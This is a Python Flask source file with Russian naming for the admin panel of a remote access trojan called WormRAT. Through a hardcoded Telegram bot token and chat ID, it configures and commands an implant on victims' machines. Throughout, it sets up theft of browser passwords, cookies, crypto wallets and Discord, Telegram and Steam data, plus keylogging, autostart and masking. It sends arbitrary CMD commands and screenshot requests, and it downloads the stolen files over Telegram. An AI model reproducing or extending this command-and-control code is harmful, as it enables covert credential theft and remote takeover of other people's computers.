#!/usr/bin/env python3
# -*- coding: utf-8 -*-
# Админ-панель WormRAT: веб-интерфейс + чтение Telegram + отправка команд

import os
import sys
import json
import time
import ssl
import html
import threading
import webbrowser
import urllib.request
import urllib.parse
from flask import Flask, request, jsonify, render_template_string, Response

_SSL_CTX = ssl._create_unverified_context()
ssl._create_default_https_context = ssl._create_unverified_context

ПАПКА = os.path.join(os.path.expanduser("~"), "WormRAT_Admin")
ФАЙЛ_КОНФИГА = os.path.join(ПАПКА, "admin_config.json")

ТОКЕН_ПО_УМОЛЧАНИЮ = "8870553187:AAHlz3Wziup5Bf8GPooLwYXc0t4pFvLUooQ"
ЧАТ_ПО_УМОЛЧАНИЮ = "8224529558"

КОНФИГ_ПО_УМОЛЧАНИЮ = {
    "токен": ТОКЕН_ПО_УМОЛЧАНИЮ,
    "чат": ЧАТ_ПО_УМОЛЧАНИЮ,
    "стиллер_вкл": True,
    "стиллер_интервал_сек": 300,
    "стиллер_браузеры": ["Edge", "Chromium", "Yandex", "Firefox"],
    "стиллер_пароли": True,
    "стиллер_куки": True,
    "стиллер_история": True,
    "стиллер_автозаполнение": True,
    "стиллер_кошельки": True,
    "стиллер_discord": True,
    "стиллер_telegram": True,
    "стиллер_steam": True,
    "кейлоггер_вкл": True,
    "кейлоггер_интервал_сек": 300,
    "автозапуск": True,
    "маскировка": True,
}


def _папка():
    os.makedirs(ПАПКА, exist_ok=True)
    return ПАПКА


def конфиг_загрузить():
    try:
        with open(ФАЙЛ_КОНФИГА, "r", encoding="utf-8") as f:
            данные = json.load(f)
        конфиг = dict(КОНФИГ_ПО_УМОЛЧАНИЮ)
        конфиг.update(данные)
        return конфиг
    except Exception:
        return dict(КОНФИГ_ПО_УМОЛЧАНИЮ)


def конфиг_сохранить(конфиг):
    try:
        _папка()
        with open(ФАЙЛ_КОНФИГА, "w", encoding="utf-8") as f:
            json.dump(конфиг, f, indent=2, ensure_ascii=False)
        return True
    except Exception:
        return False


# ============================================================
# TELEGRAM
# ============================================================
def tg_вызов(метод, параметры=None, файлы=None, токен=None):
    if not токен:
        токен = конфиг_загрузить().get("токен", "")
    if not токен:
        return {"ok": False, "error": "нет токена"}
    url = f"https://api.telegram.org/bot{токен}/{метод}"
    try:
        if файлы:
            граница = "----admin" + os.urandom(8).hex()
            тело = b""
            for k, v in (параметры or {}).items():
                тело += (f"--{граница}\r\n"
                         f"Content-Disposition: form-data; name=\"{k}\"\r\n\r\n"
                         f"{v}\r\n").encode()
            for k, (имя_файла, данные) in файлы.items():
                тело += (f"--{граница}\r\n"
                         f"Content-Disposition: form-data; name=\"{k}\"; "
                         f"filename=\"{имя_файла}\"\r\n"
                         f"Content-Type: application/octet-stream\r\n\r\n").encode()
                тело += данные + b"\r\n"
            тело += f"--{граница}--\r\n".encode()
            запрос = urllib.request.Request(url, data=тело,
                headers={"Content-Type": f"multipart/form-data; boundary={граница}"})
        else:
            данные = urllib.parse.urlencode(параметры or {}).encode()
            запрос = urllib.request.Request(url, data=данные)
        with urllib.request.urlopen(запрос, timeout=30, context=_SSL_CTX) as r:
            return json.loads(r.read().decode())
    except Exception as e:
        return {"ok": False, "error": str(e)}


def отправить_команду(текст):
    конфиг = конфиг_загрузить()
    return tg_вызов("sendMessage", {
        "chat_id": конфиг.get("чат", ""),
        "text": текст,
    })


# ============================================================
# ЧТЕНИЕ TELEGRAM (фон)
# ============================================================
_лог_сообщений = []
_сообщения_замок = threading.Lock()
_последний_offset = [0]


def _файл_offset():
    return os.path.join(ПАПКА, "admin_offset.txt")


def _загрузить_offset():
    try:
        with open(_файл_offset(), "r", encoding="utf-8") as f:
            return int(f.read().strip())
    except Exception:
        return 0


def _сохранить_offset(offset):
    try:
        _папка()
        with open(_файл_offset(), "w", encoding="utf-8") as f:
            f.write(str(offset))
    except Exception:
        pass


def _цикл_чтения():
    _последний_offset[0] = _загрузить_offset()
    while True:
        try:
            конфиг = конфиг_загрузить()
            токен = конфиг.get("токен", "")
            if not токен:
                time.sleep(5)
                continue
            r = tg_вызов("getUpdates", {
                "offset": _последний_offset[0] + 1,
                "timeout": 20,
                "allowed_updates": json.dumps(["message"]),
            }, токен=токен)
            if not r.get("ok"):
                time.sleep(3)
                continue
            for upd in r.get("result", []):
                _последний_offset[0] = max(_последний_offset[0], upd.get("update_id", 0))
                _сохранить_offset(_последний_offset[0])
                msg = upd.get("message", {})
                запись = {
                    "время": msg.get("date", int(time.time())),
                    "от": msg.get("from", {}).get("username", "?"),
                    "id_от": msg.get("from", {}).get("id", 0),
                    "текст": msg.get("text", ""),
                    "документ": None,
                    "фото": None,
                    "тип": "текст",
                }
                if "document" in msg:
                    doc = msg["document"]
                    запись["тип"] = "документ"
                    запись["документ"] = {
                        "file_id": doc.get("file_id"),
                        "file_name": doc.get("file_name", "файл"),
                        "file_size": doc.get("file_size", 0),
                        "mime": doc.get("mime_type", ""),
                    }
                    запись["подпись"] = msg.get("caption", "")
                elif "photo" in msg:
                    фото = msg["photo"][-1]
                    запись["тип"] = "фото"
                    запись["фото"] = {"file_id": фото.get("file_id")}
                    запись["подпись"] = msg.get("caption", "")
                with _сообщения_замок:
                    _лог_сообщений.append(запись)
                    if len(_лог_сообщений) > 500:
                        _лог_сообщений[:] = _лог_сообщений[-500:]
        except Exception:
            time.sleep(3)


def скачать_файл(file_id):
    конфиг = конфиг_загрузить()
    токен = конфиг.get("токен", "")
    r = tg_вызов("getFile", {"file_id": file_id}, токен=токен)
    if not r.get("ok"):
        return None, r.get("error", "?")
    file_path = r["result"]["file_path"]
    if ".." in file_path or file_path.startswith("/"):
        return None, "небезопасный путь"
    url = f"https://api.telegram.org/file/bot{токен}/{file_path}"
    try:
        данные = urllib.request.urlopen(url, timeout=60, context=_SSL_CTX).read()
        return данные, None
    except Exception as e:
        return None, str(e)


# ============================================================
# FLASK
# ============================================================
app = Flask(__name__)

HTML_ПАНЕЛЬ = r"""
<!DOCTYPE html>
<html lang="ru">
<head>
<meta charset="utf-8">
<title>WormRAT Admin</title>
<style>
* { box-sizing: border-box; }
body { margin: 0; padding: 0; font-family: -apple-system, "Segoe UI", Roboto, sans-serif; background: #0f1115; color: #e6e6e6; }
.header { background: #1a1d24; padding: 14px 22px; border-bottom: 1px solid #2a2f3a; display: flex; justify-content: space-between; align-items: center; }
.header h1 { margin: 0; font-size: 18px; color: #8be9fd; }
.header .status { font-size: 12px; color: #50fa7b; }
.layout { display: flex; min-height: calc(100vh - 52px); }
.sidebar { width: 220px; background: #1a1d24; padding: 16px 0; border-right: 1px solid #2a2f3a; }
.sidebar a { display: block; padding: 10px 22px; color: #b0b8c4; text-decoration: none; font-size: 14px; border-left: 3px solid transparent; cursor: pointer; }
.sidebar a:hover { background: #232730; color: #fff; }
.sidebar a.active { background: #232730; color: #8be9fd; border-left-color: #8be9fd; }
.main { flex: 1; padding: 24px 32px; overflow-y: auto; }
.section { display: none; }
.section.active { display: block; }
h2 { margin-top: 0; color: #8be9fd; font-size: 20px; }
h3 { color: #ffb86c; font-size: 15px; margin-top: 24px; }
.card { background: #1a1d24; border: 1px solid #2a2f3a; border-radius: 8px; padding: 16px 20px; margin-bottom: 16px; }
label { display: block; margin: 8px 0 4px; font-size: 13px; color: #b0b8c4; }
input[type="text"], input[type="number"], select, textarea { width: 100%; padding: 8px 12px; background: #0f1115; border: 1px solid #2a2f3a; border-radius: 4px; color: #e6e6e6; font-size: 14px; font-family: inherit; }
input[type="checkbox"] { margin-right: 8px; }
.checks { display: flex; flex-wrap: wrap; gap: 12px 24px; }
.checks label { display: flex; align-items: center; margin: 0; color: #e6e6e6; }
button { padding: 9px 18px; background: #8be9fd; color: #0f1115; border: none; border-radius: 4px; font-weight: 600; cursor: pointer; font-size: 14px; }
button:hover { background: #6cd4e8; }
button.danger { background: #ff5555; color: #fff; }
button.danger:hover { background: #e04545; }
button.ghost { background: #2a2f3a; color: #b0b8c4; }
button.ghost:hover { background: #3a4050; color: #fff; }
.msg { border-left: 3px solid #8be9fd; padding: 8px 12px; background: #1a1d24; margin-bottom: 8px; border-radius: 4px; font-size: 13px; }
.msg.документ { border-left-color: #50fa7b; }
.msg.фото { border-left-color: #ffb86c; }
.msg .meta { font-size: 11px; color: #6a7280; margin-bottom: 4px; }
.msg .text { color: #e6e6e6; word-break: break-all; }
.msg .file { color: #50fa7b; font-size: 12px; display: inline-block; margin-top: 4px; }
.msg .file a { color: #8be9fd; text-decoration: none; }
.msg .file a:hover { text-decoration: underline; }
.hint { font-size: 12px; color: #6a7280; margin-top: 4px; }
.log { background: #0a0c10; padding: 12px; border-radius: 4px; font-family: "Consolas", monospace; font-size: 12px; max-height: 300px; overflow-y: auto; white-space: pre-wrap; color: #b0b8c4; }
</style>
</head>
<body>
<div class="header">
    <h1>🐛 WormRAT Admin</h1>
    <div class="status" id="статус">подключение...</div>
</div>
<div class="layout">
    <div class="sidebar">
        <a class="nav-link active" data-section="подключение">🔌 Подключение</a>
        <a class="nav-link" data-section="стиллер">🕵 Стиллер</a>
        <a class="nav-link" data-section="кейлоггер">🔑 Кейлоггер</a>
        <a class="nav-link" data-section="команды">⌨️ Команды</a>
        <a class="nav-link" data-section="сообщения">📨 Сообщения</a>
        <a class="nav-link" data-section="лог">📋 Лог</a>
    </div>
    <div class="main">
        <div class="section active" id="section-подключение">
            <h2>🔌 Подключение</h2>
            <div class="card">
                <h3>Telegram-бот</h3>
                <label>Токен бота</label>
                <input type="text" id="токен" placeholder="123456:ABC-DEF...">
                <label>Chat ID (куда приходят данные)</label>
                <input type="text" id="чат" placeholder="8224529558">
                <div class="hint">Один токен и чат для админки и импланта. Имплант шлёт сюда, админка отсюда читает.</div>
            </div>
            <div class="card">
                <h3>Применить конфиг</h3>
                <button onclick="применитьКонфиг()">💾 Сохранить и отправить импланту</button>
                <button class="ghost" onclick="проверитьСвязь()">🔍 Проверить связь с ботом</button>
                <div class="hint">Конфиг сохраняется локально в admin_config.json и отправляется импланту командой /config</div>
            </div>
        </div>
        <div class="section" id="section-стиллер">
            <h2>🕵 Стиллер</h2>
            <div class="card">
                <h3>Основное</h3>
                <div class="checks">
                    <label><input type="checkbox" id="стиллер_вкл"> Включён</label>
                </div>
                <label>Интервал отправки (сек)</label>
                <input type="number" id="стиллер_интервал_сек" min="30" value="300">
                <div class="hint">Стиллер отправляет JSON-файл. Интервал в секундах.</div>
            </div>
            <div class="card">
                <h3>Браузеры</h3>
                <div class="checks" id="браузеры-чекбоксы">
                    <label><input type="checkbox" data-browser="Chrome"> Chrome</label>
                    <label><input type="checkbox" data-browser="Edge"> Edge</label>
                    <label><input type="checkbox" data-browser="Chromium"> Chromium</label>
                    <label><input type="checkbox" data-browser="Yandex"> Yandex</label>
                    <label><input type="checkbox" data-browser="Firefox"> Firefox</label>
                    <label><input type="checkbox" data-browser="Brave"> Brave</label>
                    <label><input type="checkbox" data-browser="Opera"> Opera</label>
                    <label><input type="checkbox" data-browser="Opera GX"> Opera GX</label>
                    <label><input type="checkbox" data-browser="Vivaldi"> Vivaldi</label>
                </div>
            </div>
            <div class="card">
                <h3>Что собирать</h3>
                <div class="checks">
                    <label><input type="checkbox" id="стиллер_пароли"> Пароли</label>
                    <label><input type="checkbox" id="стиллер_куки"> Куки</label>
                    <label><input type="checkbox" id="стиллер_история"> История</label>
                    <label><input type="checkbox" id="стиллер_автозаполнение"> Автозаполнение</label>
                    <label><input type="checkbox" id="стиллер_кошельки"> Кошельки</label>
                    <label><input type="checkbox" id="стиллер_discord"> Discord</label>
                    <label><input type="checkbox" id="стиллер_telegram"> Telegram</label>
                    <label><input type="checkbox" id="стиллер_steam"> Steam</label>
                </div>
            </div>
            <div class="card">
                <h3>Действия</h3>
                <button onclick="команда('stealer_now')">📦 Запустить стиллер сейчас</button>
            </div>
        </div>
        <div class="section" id="section-кейлоггер">
            <h2>🔑 Кейлоггер</h2>
            <div class="card">
                <div class="checks">
                    <label><input type="checkbox" id="кейлоггер_вкл"> Включён</label>
                </div>
                <label>Интервал отправки (сек)</label>
                <input type="number" id="кейлоггер_интервал_сек" min="10" value="300">
                <div class="hint">Как часто отправлять ZIP с логами.</div>
            </div>
            <div class="card">
                <h3>Действия</h3>
                <button onclick="команда('keylogger_now')">🔑 Забрать кейлоггер сейчас</button>
            </div>
        </div>
        <div class="section" id="section-команды">
            <h2>⌨️ Команды</h2>
            <div class="card">
                <h3>Быстрые команды</h3>
                <button onclick="команда('info')">💻 Инфа о ПК</button>
                <button onclick="команда('screen')">📸 Скриншот</button>
                <button class="danger" onclick="if(confirm('Точно самоудалить имплант на жертве?')) команда('selfdelete')">🗑 Самоудаление</button>
            </div>
            <div class="card">
                <h3>CMD-команда</h3>
                <label>Команда на жертве</label>
                <input type="text" id="cmd-текст" placeholder="ipconfig /all">
                <button onclick="выполнитьCmd()">▶️ Выполнить</button>
            </div>
            <div class="card">
                <h3>Свой конфиг JSON</h3>
                <label>JSON для отправки через /config</label>
                <textarea id="свой-json" rows="6" placeholder='{"стиллер_интервал_сек": 120}'></textarea>
                <button onclick="свойКонфиг()">📤 Отправить</button>
            </div>
        </div>
        <div class="section" id="section-сообщения">
            <h2>📨 Сообщения от импланта</h2>
            <div class="card">
                <button onclick="обновитьСообщения()">🔄 Обновить</button>
                <button class="ghost" onclick="очиститьСообщения()">🧹 Очистить локально</button>
                <div class="hint">Тут показываются все сообщения из TG-чата: JSON стиллера, ZIP кейлоггера, скриншоты и ответы.</div>
            </div>
            <div id="сообщения-контейнер"></div>
        </div>
        <div class="section" id="section-лог">
            <h2>📋 Лог</h2>
            <div class="card">
                <div class="log" id="лог-контейнер">Загрузка...</div>
            </div>
        </div>
    </div>
</div>
<script>
let текущийРаздел = "подключение";
document.querySelectorAll(".nav-link").forEach(link => {
    link.addEventListener("click", () => {
        document.querySelectorAll(".nav-link").forEach(l => l.classList.remove("active"));
        document.querySelectorAll(".section").forEach(s => s.classList.remove("active"));
        link.classList.add("active");
        const section = link.dataset.section;
        document.getElementById("section-" + section).classList.add("active");
        текущийРаздел = section;
        if (section === "сообщения") обновитьСообщения();
    });
});
async function загрузитьКонфиг() {
    const r = await fetch("/api/config");
    const к = await r.json();
    document.getElementById("токен").value = к.токен || "";
    document.getElementById("чат").value = к.чат || "";
    document.getElementById("стиллер_вкл").checked = !!к.стиллер_вкл;
    document.getElementById("стиллер_интервал_сек").value = к.стиллер_интервал_сек || 300;
    document.getElementById("кейлоггер_вкл").checked = !!к.кейлоггер_вкл;
    document.getElementById("кейлоггер_интервал_сек").value = к.кейлоггер_интервал_сек || 300;
    ["пароли","куки","история","автозаполнение","кошельки","discord","telegram","steam"].forEach(x => {
        const el = document.getElementById("стиллер_" + x);
        if (el) el.checked = !!к["стиллер_" + x];
    });
    const выбранные = к.стиллер_браузеры || [];
    document.querySelectorAll("[data-browser]").forEach(el => {
        el.checked = выбранные.includes(el.dataset.browser);
    });
}
function собратьКонфиг() {
    const браузеры = [];
    document.querySelectorAll("[data-browser]").forEach(el => {
        if (el.checked) браузеры.push(el.dataset.browser);
    });
    return {
        токен: document.getElementById("токен").value.trim(),
        чат: document.getElementById("чат").value.trim(),
        стиллер_вкл: document.getElementById("стиллер_вкл").checked,
        стиллер_интервал_сек: parseInt(document.getElementById("стиллер_интервал_сек").value) || 300,
        стиллер_браузеры: браузеры,
        стиллер_пароли: document.getElementById("стиллер_пароли").checked,
        стиллер_куки: document.getElementById("стиллер_куки").checked,
        стиллер_история: document.getElementById("стиллер_история").checked,
        стиллер_автозаполнение: document.getElementById("стиллер_автозаполнение").checked,
        стиллер_кошельки: document.getElementById("стиллер_кошельки").checked,
        стиллер_discord: document.getElementById("стиллер_discord").checked,
        стиллер_telegram: document.getElementById("стиллер_telegram").checked,
        стиллер_steam: document.getElementById("стиллер_steam").checked,
        кейлоггер_вкл: document.getElementById("кейлоггер_вкл").checked,
        кейлоггер_интервал_сек: parseInt(document.getElementById("кейлоггер_интервал_сек").value) || 300,
    };
}
async function применитьКонфиг() {
    const к = собратьКонфиг();
    const r = await fetch("/api/config", {
        method: "POST",
        headers: {"Content-Type": "application/json"},
        body: JSON.stringify(к),
    });
    const res = await r.json();
    if (res.ok) alert("Конфиг сохранён и отправлен импланту");
    else alert("Ошибка: " + res.error);
}
async function проверитьСвязь() {
    const r = await fetch("/api/check");
    const res = await r.json();
    if (res.ok) alert("Связь есть: @" + res.bot);
    else alert("Ошибка: " + res.error);
}
async function команда(имя) {
    const r = await fetch("/api/command", {
        method: "POST",
        headers: {"Content-Type": "application/json"},
        body: JSON.stringify({cmd: "/" + имя}),
    });
    const res = await r.json();
    if (res.ok) alert("Команда отправлена");
    else alert("Ошибка: " + res.error);
}
async function выполнитьCmd() {
    const текст = document.getElementById("cmd-текст").value.trim();
    if (!текст) return;
    const r = await fetch("/api/command", {
        method: "POST",
        headers: {"Content-Type": "application/json"},
        body: JSON.stringify({cmd: "/cmd " + текст}),
    });
    const res = await r.json();
    if (res.ok) alert("CMD отправлена");
    else alert("Ошибка: " + res.error);
}
async function свойКонфиг() {
    const текст = document.getElementById("свой-json").value.trim();
    if (!текст) return;
    try { JSON.parse(текст); } catch (e) { alert("Невалидный JSON"); return; }
    const r = await fetch("/api/command", {
        method: "POST",
        headers: {"Content-Type": "application/json"},
        body: JSON.stringify({cmd: "/config " + текст}),
    });
    const res = await r.json();
    if (res.ok) alert("Отправлено");
    else alert("Ошибка: " + res.error);
}
async function обновитьСообщения() {
    const r = await fetch("/api/messages");
    const список = await r.json();
    const контейнер = document.getElementById("сообщения-контейнер");
    if (список.length === 0) {
        контейнер.innerHTML = '<div class="card">Пока нет сообщений</div>';
        return;
    }
    контейнер.innerHTML = список.slice().reverse().map(m => {
        let файл = "";
        if (m.тип === "документ" && m.документ) {
            файл = `<div class="file">📎 <a href="/api/download/${m.документ.file_id}" target="_blank">${m.документ.file_name}</a> (${Math.round(m.документ.file_size/1024)} KB)</div>`;
        } else if (m.тип === "фото" && m.фото) {
            файл = `<div class="file">🖼 <a href="/api/download/${m.фото.file_id}" target="_blank">скачать фото</a></div>`;
        }
        const время = new Date((m.время || 0) * 1000).toLocaleString();
        return `<div class="msg ${m.тип}">
            <div class="meta">${время} · от: ${m.от}</div>
            <div class="text">${escapeHtml(m.текст || m.подпись || "")}</div>
            ${файл}
        </div>`;
    }).join("");
}
function escapeHtml(s) {
    return String(s).replace(/[&<>"']/g, c => ({
        "&":"&amp;","<":"&lt;",">":"&gt;",'"':"&quot;","'":"&#39;"
    }[c]));
}
async function очиститьСообщения() {
    await fetch("/api/messages/clear", {method: "POST"});
    обновитьСообщения();
}
async function обновитьЛог() {
    const r = await fetch("/api/log");
    const текст = await r.text();
    document.getElementById("лог-контейнер").textContent = текст || "пусто";
}
setInterval(async () => {
    try {
        const r = await fetch("/api/status");
        const s = await r.json();
        document.getElementById("статус").textContent = s.connected ? "🟢 бот на связи" : "🔴 нет связи";
    } catch (e) {
        document.getElementById("статус").textContent = "🔴 сервер недоступен";
    }
    if (текущийРаздел === "сообщения") обновитьСообщения();
    if (текущийРаздел === "лог") обновитьЛог();
}, 5000);
загрузитьКонфиг();
обновитьСообщения();
</script>
</body>
</html>
"""


@app.route("/")
def главная():
    return render_template_string(HTML_ПАНЕЛЬ)


@app.route("/api/config", methods=["GET"])
def api_конфиг_получить():
    return jsonify(конфиг_загрузить())


@app.route("/api/config", methods=["POST"])
def api_конфиг_сохранить():
    try:
        новый = request.get_json()
        конфиг = конфиг_загрузить()
        конфиг.update(новый)
        конфиг_сохранить(конфиг)
        текст = f"/config {json.dumps(конфиг, ensure_ascii=False)}"
        res = отправить_команду(текст)
        if res.get("ok"):
            return jsonify({"ok": True})
        return jsonify({"ok": False, "error": res.get("error", "?")})
    except Exception as e:
        return jsonify({"ok": False, "error": str(e)})


@app.route("/api/check")
def api_проверить():
    r = tg_вызов("getMe")
    if r.get("ok"):
        return jsonify({"ok": True, "bot": r["result"].get("username", "?")})
    return jsonify({"ok": False, "error": r.get("error", "?")})


@app.route("/api/status")
def api_статус():
    r = tg_вызов("getMe")
    return jsonify({"connected": bool(r.get("ok"))})


@app.route("/api/command", methods=["POST"])
def api_команда():
    try:
        данные = request.get_json()
        текст = данные.get("cmd", "")
        if not текст:
            return jsonify({"ok": False, "error": "пустая команда"})
        res = отправить_команду(текст)
        if res.get("ok"):
            return jsonify({"ok": True})
        return jsonify({"ok": False, "error": res.get("error", "?")})
    except Exception as e:
        return jsonify({"ok": False, "error": str(e)})


@app.route("/api/messages")
def api_сообщения():
    with _сообщения_замок:
        return jsonify(list(_лог_сообщений))


@app.route("/api/messages/clear", methods=["POST"])
def api_сообщения_очистить():
    with _сообщения_замок:
        _лог_сообщений.clear()
    return jsonify({"ok": True})


@app.route("/api/download/<file_id>")
def api_скачать(file_id):
    данные, ошибка = скачать_файл(file_id)
    if ошибка:
        return f"Ошибка: {ошибка}", 500
    return Response(
        данные,
        mimetype="application/octet-stream",
        headers={"Content-Disposition": f'attachment; filename="{file_id}"'},
    )


@app.route("/api/log")
def api_лог():
    try:
        with open(os.path.join(ПАПКА, "admin.log"), "r", encoding="utf-8") as f:
            return f.read()[-5000:]
    except Exception:
        return ""


def main():
    _папка()
    threading.Thread(target=_цикл_чтения, daemon=True).start()
    порт = 5000
    try:
        webbrowser.open(f"http://127.0.0.1:{порт}")
    except Exception:
        pass
    try:
        app.run(host="127.0.0.1", port=порт, debug=False, use_reloader=False)
    except OSError:
        порт = 5001
        try:
            webbrowser.open(f"http://127.0.0.1:{порт}")
        except Exception:
            pass
        app.run(host="127.0.0.1", port=порт, debug=False, use_reloader=False)


if __name__ == "__main__":
    main()
